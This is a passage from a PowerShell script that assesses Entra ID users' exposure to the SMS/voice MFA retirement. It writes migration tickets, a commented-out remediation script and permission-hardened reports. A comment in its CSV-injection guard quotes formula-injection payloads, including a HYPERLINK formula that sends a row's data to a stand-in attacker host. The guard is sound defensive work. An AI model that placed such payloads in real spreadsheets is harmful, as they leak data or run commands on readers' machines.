        $batchedBlocked = @($batchedHigh | Where-Object { (Test-RowFlag $_.BlockedAtRetirement) -and -not (Test-RowFlag (Get-PropertyValue $_ 'ExternalUser')) })
        $batchedExternal = @($batchedHigh | Where-Object { (Test-RowFlag $_.BlockedAtRetirement) -and (Test-RowFlag (Get-PropertyValue $_ 'ExternalUser')) })
        $blockedLine = if ($batchedBlocked.Count -gt 0) {
            "Of these, $($batchedBlocked.Count) hold a phone as their ONLY method that satisfies MFA and $stoppedPhrase. Work those first: $(($batchedBlocked | Select-Object -First 10 | ForEach-Object { $_.UserPrincipalName }) -join ', ')$(if ($batchedBlocked.Count -gt 10) { ', ...' })"
        } elseif ($batchedExternal.Count -eq 0) { "${notStoppedPhrase}: each holds a method that survives, so this is migration work rather than rescue." }
        else { '' }
        if ($batchedExternal.Count -gt 0) {
            # Not "each holds a method that survives" when an external user here does not.
            $lead = if ($blockedLine) { "$blockedLine`nSeparately, " } else { 'Of these, ' }
            $blockedLine = "$lead$($batchedExternal.Count) $(if ($batchedExternal.Count -eq 1) { 'is an external user' } else { 'are external users' }) whose only MFA method here is a phone. They cannot register a passkey in this tenant yet, so the campaign lists and the group-import file already leave them out; give them Microsoft Authenticator or another surviving method instead: $(($batchedExternal | Select-Object -First 10 | ForEach-Object { $_.UserPrincipalName }) -join ', ')$(if ($batchedExternal.Count -gt 10) { ', ...' })"
        }
        $batchedExternalOther = @($batchedHigh | Where-Object { -not (Test-RowFlag $_.BlockedAtRetirement) -and (Test-RowFlag (Get-PropertyValue $_ 'ExternalUser')) })
        if ($batchedExternalOther.Count -gt 0) {
            $otherLine = "Also in this count, $($batchedExternalOther.Count) $(if ($batchedExternalOther.Count -eq 1) { 'is an external user who is not phone-only' } else { 'are external users who are not phone-only' }). The campaign cannot reach them either; confirm each holds Microsoft Authenticator or another surviving method here, or trust MFA from their home tenant: $(($batchedExternalOther | Select-Object -First 10 | ForEach-Object { $_.UserPrincipalName }) -join ', ')$(if ($batchedExternalOther.Count -gt 10) { ', ...' })"
            $blockedLine = if ($blockedLine) { "$blockedLine`n$otherLine" } else { $otherLine }
        }
        $campaignLine = if ($today -lt $autoEnable) {
            'rather than waiting for the Microsoft-managed default to fire on 2026-09-01.'
        } else {
            'now that the Microsoft-managed default has been in effect since 2026-09-01.'
        }
        $body = @"
BULK PASSKEY MIGRATION CAMPAIGN

Affected users: $($batchedHigh.Count)
$blockedLine
Full list: see the remediation group CSV produced alongside this export.

Why this ticket exists
These users are targeted by the SMS/voice authentication methods policy and have no
phishing-resistant method registered. Individually ticketing them is not practical at this
volume; run a scoped campaign instead.

Actions
1. Create a security group containing this population. The remediation group CSV is the
   membership list, ready for bulk import.
2. Send the awareness communication BEFORE any nudge fires. A prompt that arrives without
   warning generates help desk volume.
3. Run a registration campaign scoped to that group $campaignLine
4. Re-run the assessment on a cadence to track completion. The registration report lags,
   so do not expect an immediate drop after the campaign starts.
5. Once the population is migrated, remove SMS and voice from the authentication methods
   policy scope.

First 10 users (full list in the remediation group CSV):
$sample
"@
        $tickets.Add((New-Ticket -Priority 'P2 - High' `
            -Summary "Passkey migration campaign: $($batchedHigh.Count) users" `
            -Description $body -DueDate $primaryDeadline -Category 'Identity / MFA migration' `
            -Risk 'High'))
    }

    # Moderate is a single investigation ticket, not per-user work. The finding is about
    # the tenant configuration, not about any individual in the list.
    if ($moderateRows.Count -gt 0) {
        $sample = ($moderateRows | Select-Object -First 10 | ForEach-Object { "  - $($_.DisplayName) <$($_.UserPrincipalName)> [$($_.PhoneMethodsRegistered)]" }) -join "`n"
        # Step 4 tells somebody to confirm a phishing-resistant method before removing a
        # phone. For an external user that means a passkey, which cannot be registered for
        # them in this tenant, so they are named with the method that can be confirmed.
        $moderateExternal = @($moderateRows | Where-Object { Test-RowFlag (Get-PropertyValue $_ 'ExternalUser') })
        $externalAction = if ($moderateExternal.Count -gt 0) {
            $externalUpns = ($moderateExternal | ForEach-Object { $_.UserPrincipalName }) -join ', '
            $noun = if ($moderateExternal.Count -eq 1) { '1 is an external user' } else { "$($moderateExternal.Count) are external users" }
            $passkeyState = if ($Now -lt [datetime]'2027-07-01') { 'cannot be registered for external users in this tenant
   yet' } else { 'could not be registered for external users in this tenant
   when assessed' }
            @"

5. Of these, $noun. A passkey $passkeyState (https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues),
   so for them confirm Microsoft Authenticator or another surviving method here, or trust
   MFA from their home tenant in cross-tenant access settings, before removing a phone:
   $externalUpns
"@
        } else { '' }
        $body = @"
VALIDATE LEGACY PER-USER MFA EXPOSURE

Affected users: $($moderateRows.Count)

Why this ticket exists
These users have a phone-based authentication method registered but did not resolve into
the modern authentication methods policy scope for SMS or voice. That usually means one of:

  - They are enabled for SMS or voice through legacy per-user MFA service settings, which
    ARE in scope for the retirement and which this assessment cannot read.
  - Phone numbers were registered under legacy policy and never cleaned up.
  - The registration report is stale relative to a recent policy change.

The first case is the one that matters. Those users are exposed to the 2027-02-01 cutoff
and will not appear in any assessment that only reads the modern policy.

Actions
1. Check legacy per-user MFA service settings for this population.
2. If users are enabled for SMS or voice there, convert them to the modern authentication
   methods policy so the exposure becomes measurable.
3. Fold any confirmed exposure into the main migration campaign.
4. For users who are simply carrying a stale phone registration, remove it once a
   phishing-resistant method is confirmed. This reduces account-recovery attack surface
   independently of the retirement.$externalAction

First 10 users:
$sample
"@
        $tickets.Add((New-Ticket -Priority 'P3 - Moderate' `
            -Summary "Validate legacy per-user MFA exposure: $($moderateRows.Count) users" `
            -Description $body -DueDate $moderateDeadline -Category 'Identity / configuration review' `
            -Risk 'Moderate'))
    }

    Export-AssessmentCsv -Data $tickets.ToArray() -Path $Path -SkipAclHardening:$SkipAclHardening

    # History carries forward everything it already held plus everyone ticketed this run,
    # so a user who remediates and later regresses is still recognized as previously seen.
    $updatedHistory = @{}
    foreach ($key in $History.Keys) { $updatedHistory[[string]$key] = [string]$History[$key] }
    foreach ($row in @($criticalRows) + @($highRows) + @($moderateRows)) {
        $id = [string]$row.UserId
        if (-not [string]::IsNullOrWhiteSpace($id)) { $updatedHistory[$id] = [string]$row.Risk }
    }

    return [PSCustomObject]@{
        Path       = $Path
        Count      = $tickets.Count
        Suppressed = $suppressed
        History    = $updatedHistory
    }
}

function New-RemediationScript {
    <#
    .SYNOPSIS
        Writes a PowerShell script of remediation commands for a human to review and run.
    .DESCRIPTION
        This assessment does not write to a tenant, and this function does not change that:
        it produces a file. Nothing in it executes here, and the file it writes does nothing
        until somebody opens it, reads it, and runs it themselves.

        That boundary is deliberate rather than timid. The central remediation cannot be
        automated at all -- there is no Graph call that registers a passkey for somebody,
        because registration requires the user present with their device. What can be
        automated is the supporting cast, and the order it goes in is the whole point:

            1. Issue a Temporary Access Pass, so the user can register a passkey WITHOUT
               the phone they are about to lose. Skipping this is what strands people.
            2. The user registers. A human step, and the script says so and stops.
            3. Verify the new method exists.
            4. Only then remove the phone method.

        Every generated block is commented in that order, with the removal commented out.
        Removing a phone method before a replacement is confirmed working is precisely the
        lockout this entire tool exists to prevent, so the one destructive line in the file
        is the one line that will not run until a person deletes a comment marker.
    #>
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows,
        [Parameter(Mandatory)][string]$Path,
        [string]$Customer,
        [Parameter(Mandatory)][string]$GeneratedFrom,

        # Taken as a parameter rather than read out of the caller's scope. Reaching into
        # ambient state works until something calls this from somewhere else -- a test, the
        # sample generator -- and then it is a variable nobody can see being read.
        [switch]$SkipAclHardening
    )

    # Values from the tenant land in this file's text, and the operator is told to run the
    # file. A line break inside one would end the comment it sits in and start a live
    # statement, so control characters and Unicode line separators are flattened to spaces
    # before any value is written. "#>" is broken up too: in the <# #> header it would close
    # the comment mid-line (block comments do not nest, so "<#" is harmless). Nested so every
    # caller that lifts this function gets it.
    function ConvertTo-InertScriptText([object]$Value) {
        return (([string]$Value) -replace '[\p{Cc}\u2028\u2029]', ' ') -replace '#>', '# >'
    }

    $targets = @($Rows | Where-Object { $_.Risk -in @('Critical', 'High', 'Moderate') })

    $label = if ([string]::IsNullOrWhiteSpace($Customer)) { 'this tenant' } else { ConvertTo-InertScriptText $Customer }
    $lines = [System.Collections.Generic.List[string]]::new()

    [void]$lines.Add('<#')
    [void]$lines.Add("    Remediation commands for $label, generated from:")
    [void]$lines.Add("      $(ConvertTo-InertScriptText $GeneratedFrom)")
    [void]$lines.Add('')
    [void]$lines.Add('    THIS FILE HAS NOT BEEN RUN. It was written by a read-only assessment that does')
    [void]$lines.Add('    not modify tenants. Read it before you run any of it.')
    [void]$lines.Add('')
    [void]$lines.Add('    The order below matters more than the commands do. A passkey cannot be')
    [void]$lines.Add('    registered for somebody by any API -- the user has to be present -- so each')
    [void]$lines.Add('    block issues a Temporary Access Pass first, which is what lets them register')
    [void]$lines.Add('    without the phone they are about to lose. The line that removes the phone is')
    [void]$lines.Add('    commented out on purpose: removing it before a replacement is confirmed is the')
    [void]$lines.Add('    exact lockout the assessment exists to prevent.')
    [void]$lines.Add('')
    [void]$lines.Add('    Permissions these need are WRITE permissions, well beyond the read-only set')
    [void]$lines.Add('    the assessment used:')
    [void]$lines.Add('      UserAuthenticationMethod.ReadWrite.All   TAP issuance, phone removal')
    [void]$lines.Add('      Policy.ReadWrite.AuthenticationMethod    per-user MFA state')
    [void]$lines.Add('#>')
    [void]$lines.Add('')
    [void]$lines.Add('#Requires -Version 7.4')
    [void]$lines.Add('#Requires -Modules Microsoft.Graph.Authentication')
    [void]$lines.Add('')
    [void]$lines.Add('Set-StrictMode -Version Latest')
    [void]$lines.Add("$" + "ErrorActionPreference = 'Stop'")
    [void]$lines.Add('')
    [void]$lines.Add('throw ''Read this script, delete this throw, then run the blocks you want. It will not run as generated.''')
    [void]$lines.Add('')
    [void]$lines.Add('# Connect-MgGraph -Scopes UserAuthenticationMethod.ReadWrite.All, Policy.ReadWrite.AuthenticationMethod')
    [void]$lines.Add('')

    if ($targets.Count -eq 0) {
        [void]$lines.Add('# No user in an actionable band. Nothing to remediate.')
    }

    foreach ($row in $targets) {
        $upn = ConvertTo-InertScriptText (Get-PropertyValue $row 'UserPrincipalName')
        # The id is spliced into single-quoted URIs on lines the operator uncomments, so a
        # quote in it (curly ones count in PowerShell) would end the string. Escaped with
        # the parser's own rules rather than a hand-written list of quote characters.
        $id = [System.Management.Automation.Language.CodeGeneration]::EscapeSingleQuotedStringContent(
            (ConvertTo-InertScriptText (Get-PropertyValue $row 'UserId')))
        # Via Get-PropertyValue, not direct access: under StrictMode a property the row
        # shape does not carry throws, and this function is reachable with either the full
        # assessment row or the narrower action-list row. That mistake has crashed this
        # script three times now.
        $age = ConvertTo-InertScriptText (Get-PropertyValue $row 'DaysSinceLastSignIn')
        $legacyState = ConvertTo-InertScriptText (Get-PropertyValue $row 'PerUserMfaState')

        [void]$lines.Add('# ---------------------------------------------------------------------------')
        [void]$lines.Add("# $(ConvertTo-InertScriptText (Get-PropertyValue $row 'DisplayName'))  <$upn>")
        [void]$lines.Add("#   Risk $(ConvertTo-InertScriptText (Get-PropertyValue $row 'Risk')); blocked at retirement: $(ConvertTo-InertScriptText (Get-PropertyValue $row 'BlockedAtRetirement')); last sign-in: $age")
        [void]$lines.Add("#   Phone methods: $(ConvertTo-InertScriptText (Get-PropertyValue $row 'PhoneMethodsRegistered'))")

        # A stale account is a different ticket, and saying so here saves somebody
        # scheduling a call with a person who left.
        if ($age -eq $script:SignInAgeNever -or ($age -as [int]) -ge $script:StaleSignInDays) {
            [void]$lines.Add('#   STALE. Confirm this account still belongs to somebody before doing any of this.')
            [void]$lines.Add('#   A dormant account is a deprovisioning ticket, not a passkey one.')
        }

        if ($legacyState -in @('enabled', 'enforced')) {
            [void]$lines.Add("#   In legacy per-user MFA ($legacyState). Convert first, or the")
            [void]$lines.Add('#   registration campaign will never reach them.')
            [void]$lines.Add("# Invoke-MgGraphRequest -Method PATCH -Uri 'https://graph.microsoft.com/beta/users/$id/authentication/requirements' -Body @{ perUserMfaState = 'disabled' }")
        }

        [void]$lines.Add('# 1. Temporary Access Pass, so they can register without the phone.')
        [void]$lines.Add("# Invoke-MgGraphRequest -Method POST -Uri 'https://graph.microsoft.com/v1.0/users/$id/authentication/temporaryAccessPassMethods' -Body @{ isUsableOnce = `$false; lifetimeInMinutes = 480 }")
        [void]$lines.Add('# 2. The user registers a passkey at https://aka.ms/mysecurityinfo. Human step.')
        [void]$lines.Add('# 3. Confirm the new method exists before touching the old one.')
        [void]$lines.Add("# Invoke-MgGraphRequest -Method GET -Uri 'https://graph.microsoft.com/v1.0/users/$id/authentication/methods'")
        [void]$lines.Add('# 4. LAST. Only after step 3 shows a surviving method.')
        [void]$lines.Add("#    List, then delete by the id it returns:")
        [void]$lines.Add("# Invoke-MgGraphRequest -Method GET -Uri 'https://graph.microsoft.com/v1.0/users/$id/authentication/phoneMethods'")
        [void]$lines.Add("# Invoke-MgGraphRequest -Method DELETE -Uri 'https://graph.microsoft.com/v1.0/users/$id/authentication/phoneMethods/<id-from-above>'")
        [void]$lines.Add('')
    }

    $content = ($lines -join [Environment]::NewLine)
    $directory = Split-Path -Parent $Path
    if ($directory) { New-ProtectedDirectory -Path $directory -SkipAclHardening:$SkipAclHardening }
    Write-ProtectedFile -TargetPath $Path -SkipAclHardening:$SkipAclHardening -Writer {
        param([string]$Destination)
        Set-Content -LiteralPath $Destination -Value $content -Encoding utf8
    }
    return (Resolve-Path -LiteralPath $Path).Path
}

function New-ProtectedDirectory {
    # Creates a report folder, and each missing parent, owner-only. The files inside are
    # already private, but a folder New-Item creates takes the umask (0755 on most Linux
    # hosts) or the parent's inherited ACL, so any local account could list it -- and the
    # file names carry the customer label and say which file is the targeting list.
    #
    # Only levels this call creates are restricted. A folder that already exists was chosen
    # by the operator (C:\Reports, a home directory) and changing its permissions would be
    # a surprise this tool has no business springing. -SkipAclHardening, as everywhere,
    # leaves permissions as the location gives them.
    #
    # Under a shared parent (/tmp, a team share) another account can win the race and create
    # a level first, or plant a link where the folder should be. CreateDirectory succeeds
    # quietly on an existing folder, so without the checks below the reports would land in a
    # folder somebody else owns and can read. A level this call meant to create that already
    # exists, a link, or a folder owned by another account (Administrators is accepted on
    # Windows, where it owns folders an elevated operator creates) stops the run instead.
    param(
        [Parameter(Mandatory)][string]$Path,
        [switch]$SkipAclHardening
    )

    $assertOwned = {
        param([string]$Folder)
        $item = Get-Item -LiteralPath $Folder -Force -ErrorAction Stop
        if ($item.LinkType -or ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)) {
            throw "Refusing to write reports into $Folder`: it is a link, so its contents would land wherever it points."
        }
        if ($IsWindows) {
            $owner = (Get-Acl -LiteralPath $Folder).GetOwner([System.Security.Principal.SecurityIdentifier]).Value
            $owned = $owner -in @([System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value, 'S-1-5-32-544')
        }
        else {
            $owned = [string]$item.User -eq [System.Environment]::UserName
        }
        if (-not $owned) {
            throw "Refusing to write reports into $Folder`: it is owned by another account, which could read them. Choose a folder this account owns."
        }
    }

    $full = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
    $missing = [System.Collections.Generic.List[string]]::new()
    $cursor = $full
    while ($cursor -and -not (Test-Path -LiteralPath $cursor)) {
        $missing.Insert(0, $cursor)
        $cursor = Split-Path -Parent $cursor
    }
    if ($missing.Count -eq 0 -and -not $SkipAclHardening) { & $assertOwned $full }

    foreach ($level in $missing) {
        if (-not $SkipAclHardening -and (Test-Path -LiteralPath $level)) {
            throw "Refusing to write reports into $level`: it appeared while this run was creating it, so another account may control it."
        }
        if (-not $IsWindows -and -not $SkipAclHardening) {
            # 0700 at creation, so there is no moment the folder is listable. The umask can
            # only narrow it further.
            [void][System.IO.Directory]::CreateDirectory($level, [System.IO.UnixFileMode]448)
        }
        else {
            New-Item -ItemType Directory -Path $level -Force | Out-Null
        }
        if (-not $SkipAclHardening) {
            & $assertOwned $level
            Protect-OutputFile -Path $level -Directory
        }
    }
}

function Write-ProtectedFile {
    # Every report file is written through here, so none is ever readable by another local
    # account, and none is ever visible under its real name half-written.
    #
    # Two failures this closes. A file created by Export-Csv or Set-Content takes the umask
    # (0644 on most Linux hosts, inherited ACLs on a Windows share), and used to be narrowed
    # only after every row was already in it -- anyone who opened it in that window kept the
    # handle and could read the lot. And a run stopped mid-write left a truncated CSV under
    # the final name, which looks exactly like a complete one.
    #
    # So: create an empty temporary file beside the target, private from the moment it
    # exists (0600 or an owner-only ACL at creation, then Protect-OutputFile), write into
    # it, and rename it over the target only once the write has finished. A rename within
    # one folder replaces the old file in one step and keeps the new file's permissions.
    param(
        [Parameter(Mandatory)][string]$TargetPath,
        # Receives the temporary path and writes the content to it. Must not refer to
        # $TargetPath: the caller's own variables are visible to it, this one is not its own.
        [Parameter(Mandatory)][scriptblock]$Writer,
        [switch]$SkipAclHardening
    )

    # Resolved to a full path first: the .NET calls below resolve a relative path against the
    # process directory, which is not PowerShell's current location.
    $target = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($TargetPath)
    if (Test-Path -LiteralPath $target -PathType Container) {
        throw "Cannot write $target`: a folder already has that name."
    }
    $directory = Split-Path -Parent $target
    New-ProtectedDirectory -Path $directory -SkipAclHardening:$SkipAclHardening
    $temp = Join-Path $directory ('.{0}.{1}.partial' -f [System.IO.Path]::GetFileName($target), [guid]::NewGuid().ToString('n'))

    $currentSid = if ($IsWindows) { [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value }
    $allowedSids = @($currentSid, 'S-1-5-32-544')

    # Created already private rather than narrowed afterwards. On Linux and macOS that is
    # mode 0600 at creation (.NET 7, so PowerShell 7.3+; resolved by name so this still
    # parses on an older PowerShell). On Windows the file is created with an owner-only,
    # non-inheriting ACL: created plainly it would inherit the folder's ACL for the moment
    # before Protect-OutputFile ran, and anyone allowed by it could open a handle then and
    # keep it while the report was written.
    $optionsType = 'System.IO.FileStreamOptions' -as [type]
    $modeType = 'System.IO.UnixFileMode' -as [type]
    if (-not $IsWindows -and -not $SkipAclHardening -and $optionsType -and $modeType -and $optionsType.GetProperty('UnixCreateMode')) {
        $options = $optionsType::new()
        $options.Mode = [System.IO.FileMode]::CreateNew
        $options.Access = [System.IO.FileAccess]::Write
        $options.UnixCreateMode = [Enum]::ToObject($modeType, 384)
        [System.IO.FileStream]::new($temp, $options).Dispose()
    }
    elseif ($IsWindows -and -not $SkipAclHardening) {
        $security = [System.Security.AccessControl.FileSecurity]::new()
        $security.SetAccessRuleProtection($true, $false)
        foreach ($sid in $allowedSids) {
            $security.AddAccessRule([System.Security.AccessControl.FileSystemAccessRule]::new(
                    [System.Security.Principal.SecurityIdentifier]::new($sid),
                    [System.Security.AccessControl.FileSystemRights]::FullControl,
                    [System.Security.AccessControl.AccessControlType]::Allow))
        }
        [System.IO.FileSystemAclExtensions]::Create(
            [System.IO.FileInfo]::new($temp), [System.IO.FileMode]::CreateNew,
            [System.Security.AccessControl.FileSystemRights]::Write, [System.IO.FileShare]::None,
            4096, [System.IO.FileOptions]::None, $security).Dispose()
    }
    else {
        [System.IO.File]::Open($temp, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write).Dispose()
    }

    # Checked before the write and again before the rename. The second check is for the
    # Writer's window: another process with rights in the folder could swap the temporary
    # file for a link or a file of its own, and the rename would then publish whatever that
    # is under the report's name. So it must still be a plain file, owned by this account,
    # and private.
    $assertPrivate = {
        param([string]$File)
        $private = $false
        try {
            $item = Get-Item -LiteralPath $File -Force -ErrorAction Stop
            $plain = -not $item.PSIsContainer -and -not $item.LinkType -and
                -not ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)
            if ($plain -and $IsWindows) {
                $acl = Get-Acl -LiteralPath $File
                $rules = @($acl.GetAccessRules($true, $true, [System.Security.Principal.SecurityIdentifier]))
                $private = $acl.GetOwner([System.Security.Principal.SecurityIdentifier]).Value -in $allowedSids -and
                    $acl.AreAccessRulesProtected -and $rules.Count -gt 0 -and
                    @($rules | Where-Object { $_.IdentityReference.Value -notin $allowedSids }).Count -eq 0
            }
            elseif ($plain -and $modeType) {
                $private = [string]$item.User -eq [System.Environment]::UserName -and
                    [int]([System.IO.FileInfo]::new($File).UnixFileMode) -eq 384
            }
        }
        catch { $private = $false }
        if (-not $private) {
            throw "Could not keep $TargetPath restricted to this account, so nothing was written to it. Write to a filesystem that supports permissions in a folder no other account can write to, run on PowerShell 7.3 or later on Linux and macOS, or pass -SkipAclHardening to accept the default permissions knowingly."
        }
    }

    try {
        # Narrowed while still empty, and checked: nothing is written until the file is
        # verifiably private. Protect-OutputFile only warns when a filesystem refuses a
        # permission change, which is right for a finished file but not here, where it would
        # mean writing the report into a file anyone can read. Writing into an existing file
        # keeps its permissions, and so does the rename below.
        if (-not $SkipAclHardening) {
            Protect-OutputFile -Path $temp
            & $assertPrivate $temp
        }
        & $Writer $temp
        if (-not $SkipAclHardening) { & $assertPrivate $temp }
        # File.Move rather than Move-Item: Move-Item puts the file INSIDE a folder of that
        # name instead of failing, and overwrite:$true is a single rename on the same volume.
        [System.IO.File]::Move($temp, $target, $true)
    }
    catch {
        Remove-Item -LiteralPath $temp -Force -ErrorAction SilentlyContinue
        throw
    }
}

function Protect-CsvInjection {
    # CSV/formula injection. A display name of "=cmd|'/c calc'!A1" or
    # "=HYPERLINK(""http://attacker/""&A1,""Click"")" executes when the report is opened in
    # Excel, exfiltrating the row it sits next to. Display names are attacker-influenceable
    # in tenants that allow self-service profile edits or B2B invites, and this report is
    # specifically a file that a manager will open in Excel. Prefixing the value with a
    # single quote makes Excel treat it as literal text.
    #
    # The trigger is looked for past any leading whitespace or control characters, and in
    # its full-width forms (U+FF1D, U+FF0B, U+FF0D, U+FF20) as well. That part is
    # precautionary: LibreOffice 24.2 was observed to evaluate only an unpadded "=", and
    # Excel's handling of padded or full-width triggers has not been verified. A value is
    # only ever prefixed, never altered, so nothing a reader needs is lost.
    #
    # Applied at export time only, so in-memory objects stay pristine for the HTML path,
    # which has its own encoding. Identical copies live in the sweep and the comparison
    # script; tests/Sanitization.Tests.ps1 keeps them identical.
    param([Parameter(ValueFromPipeline)][object]$InputObject)

    process {
        $triggers = @('=', '+', '-', '@', [char]0xFF1D, [char]0xFF0B, [char]0xFF0D, [char]0xFF20)
        $clone = [ordered]@{}
        foreach ($property in $InputObject.PSObject.Properties) {
            $value = $property.Value
            if ($value -is [string] -and $value.Length -gt 0) {
                $lead = $null
                foreach ($character in $value.ToCharArray()) {
                    if (-not ([char]::IsWhiteSpace($character) -or [char]::IsControl($character))) { $lead = $character; break }
                }
                $startsHidden = [char]::IsWhiteSpace($value[0]) -or [char]::IsControl($value[0])
                if ($value[0] -in $triggers -or $value[0] -in @([char]9, [char]10, [char]13) -or
                    ($startsHidden -and $null -ne $lead -and $lead -in $triggers)) {
                    $value = "'" + $value
                }
            }
            $clone[$property.Name] = $value
        }
        [PSCustomObject]$clone
    }
}

function Protect-OutputFile {
    # Every artefact this script writes is a targeting list: it names privileged accounts
    # and states which of them lack a phishing-resistant method. A new file takes its
    # permissions from where it lands -- on a shared reports folder that can mean everyone,
    # and on Linux or macOS it means whatever the umask allows, which on most distributions
    # leaves the file world-readable.
    #
    # Windows: break inheritance, then grant the file owner and local Administrators only.
    # Linux and macOS: 0600 for a file, 0700 for a directory. The API that sets it arrived
    # in .NET 7; every supported runtime (#Requires 7.4) has it.
    param(
        [Parameter(Mandatory)][string]$Path,
        [switch]$Directory
    )

    try {
        if ($IsWindows) {
            $acl = Get-Acl -LiteralPath $Path
            $acl.SetAccessRuleProtection($true, $false)   # break inheritance, drop inherited rules
            foreach ($existing in @($acl.Access)) { [void]$acl.RemoveAccessRule($existing) }

            $identities = @(
                [System.Security.Principal.WindowsIdentity]::GetCurrent().User
                (New-Object System.Security.Principal.SecurityIdentifier 'S-1-5-32-544')  # BUILTIN\Administrators
            )
            foreach ($identity in $identities) {
                $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
                    $identity, 'FullControl', 'Allow')))
            }
            Set-Acl -LiteralPath $Path -AclObject $acl
            return
        }

        # 0600 (384) for a file, 0700 (448) for a directory: a directory needs the execute
        # bit or its owner cannot open it, which would break the sweep rather than protect
        # it. File::SetUnixFileMode is the setter for both; there is no Directory:: form.
        $mode = [System.IO.UnixFileMode]$(if ($Directory) { 448 } else { 384 })
        [System.IO.File]::SetUnixFileMode($Path, $mode)
    }
    catch {
        # Network shares, FAT volumes, and some container filesystems reject permission
        # changes outright. Warn rather than fail: losing the report is worse than losing
        # the hardening, but the operator has to know which of the two they got.
        Write-Warning "Could not restrict permissions on $Path. Verify access controls manually. $($_.Exception.Message)"
    }
}

function Export-AssessmentCsv {
    # Single choke point for every CSV this script writes, so injection protection and
    # ACL hardening cannot be forgotten on a future export.
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Data,
        [Parameter(Mandatory)][string]$Path,

        # Taken as a parameter rather than read out of the caller's scope. These file-writing
        # helpers are lifted into tests and into examples/New-ExampleOutput.ps1, where an
        # ambient read is a variable nobody can see being consulted -- and static analysis
        # flags it as dead in the caller, which is how it reached CI twice.
        [switch]$SkipAclHardening,

        # The column names to write when $Data is empty. Export-Csv takes its header from
        # the first object, so an empty collection produces a file containing nothing but a
        # byte-order mark -- which Import-Csv reads as zero rows with zero columns, and a
        # spreadsheet opens as blank. For the campaign list that is the wrong answer to the
        # best possible outcome: a tenant where nobody needs targeting should hand back an
        # empty list with the expected headers, not a file that looks like a failed run.
        #
        # Optional, so every existing caller keeps its current behaviour exactly.
        [string[]]$HeaderWhenEmpty = @()
    )

    # Prepared here rather than inside the writer, so the parameters are visibly used.
    if ($Data.Count -eq 0 -and $HeaderWhenEmpty.Count -gt 0) {
        # Quoted every field, matching what Export-Csv itself writes, so the header a
        # zero-row file carries is byte-identical to the header a one-row file carries.
        $header = (($HeaderWhenEmpty | ForEach-Object { '"' + ($_ -replace '"', '""') + '"' }) -join ',')
        $writeCsv = { param([string]$Destination) Set-Content -LiteralPath $Destination -Value $header -Encoding utf8BOM }
    }
    else {
        $guardedRows = @($Data | Protect-CsvInjection)
        $writeCsv = { param([string]$Destination) $guardedRows | Export-Csv -LiteralPath $Destination -NoTypeInformation -Encoding utf8BOM }
    }
    Write-ProtectedFile -TargetPath $Path -Writer $writeCsv -SkipAclHardening:$SkipAclHardening
}

# ---------------------------------------------------------------------------
# Execution
# ---------------------------------------------------------------------------

Assert-GraphDependency

# One clock for the run. Calling Get-Date per row would measure a 300-user tenant's first
# and last rows against different instants, which is a silly way to get an off-by-one.
$assessmentStartUtc = (Get-Date).ToUniversalTime()
# The tense of every console line about the retirement, fixed once from the run's start.
$retirementWording = Get-RetirementWording -Now $assessmentStartUtc

# Normalize before connecting, so a sign-in name becomes the tenant it belongs to rather
# than an error from Graph that names neither the problem nor the fix.
$TenantId = Resolve-TenantIdentifier -Value $TenantId

$graphContext = Connect-AssessmentGraph

if (-not $OutputPath) {
    $baseDirectory = if ($PSScriptRoot) { $PSScriptRoot } else { (Get-Location).Path }
    $OutputPath = Get-DefaultOutputPath -CustomerName $CustomerName `
        -Account ([string](Get-PropertyValue $graphContext 'Account')) `
        -TenantId $TenantId -TenantGuid ([string]$graphContext.TenantId) `
        -BaseDirectory $baseDirectory -RunDate $assessmentStartUtc -TenantProfileName $script:TenantProfileName
    Write-Host "Writing to: $OutputPath" -ForegroundColor Cyan
}

Write-Host 'Reading enabled users (members and guests)...' -ForegroundColor Cyan

# signInActivity is asked for so a work queue can distinguish a person from an account a
# leaver process missed. Two constraints come with it, both from Microsoft's own docs:
# selecting it caps the page size at 500 rather than 999, and it needs Entra ID P1 or P2.
#
# A tenant without that licensing must still get an assessment, so the whole query falls
# back to the plain one rather than failing. Losing the staleness column is a smaller loss
# than losing the run, and every row then says so rather than reading as "signed in today".
# assignedLicenses narrows the group-import file to people who hold a license: shared
# mailboxes, room accounts and service identities are enabled users too, and a campaign
# group that nudges them to register a passkey reaches nobody. Group-based licenses are
# included in this property, so it reflects what the tenant actually assigns.
#
# identities and externalUserState decide which retirement date applies (Test-ExternalUser).
# Both are returned only on $select, and both are listable on /users.
$userSelect = 'id,displayName,userPrincipalName,userType,accountEnabled,assignedLicenses,identities,externalUserState'
$signInActivityAvailable = $true
try {
    $users = Get-GraphCollection -Uri "$script:GraphBase/users?`$select=$userSelect,signInActivity&`$top=500"
}
catch {
    $signInActivityAvailable = $false
    Write-Warning "Sign-in activity could not be read, so account staleness is unavailable: $($_.Exception.Message)"
    Write-Warning 'This usually means the tenant lacks Entra ID P1/P2. The assessment continues; DaysSinceLastSignIn will read (not available).'
    $users = Get-GraphCollection -Uri "$script:GraphBase/users?`$select=$userSelect&`$top=999"
}
$enabledUsers = @($users | Where-Object { (Get-PropertyValue $_ 'accountEnabled') -eq $true })

# License state by user id, read once here and used only for the group-import file. Three
# states, not two: an empty array is an answer (no license), an absent property is not --
# Graph omits what it did not return, and an unknown state must never be read as licensed.
$licenseStateById = @{}
foreach ($user in $enabledUsers) {
    $id = [string](Get-PropertyValue $user 'id')
    if (-not $id) { continue }
    $property = $user.PSObject.Properties['assignedLicenses']
    $licenseStateById[$id] = if ($null -eq $property -or $null -eq $property.Value) { 'unknown' }
    elseif (@($property.Value).Count -gt 0) { 'licensed' }
    else { 'unlicensed' }
}
if ($enabledUsers.Count -eq 0) { throw 'No enabled users were returned. Verify the signed-in account has User.Read.All.' }

# Everyone the filter removed, so the assessment's own arithmetic reconciles: directory
# total = assessed + skipped. Without it, a user dropped for any reason -- genuinely
# disabled, or accountEnabled not coming back readable -- leaves no trace, and there is no
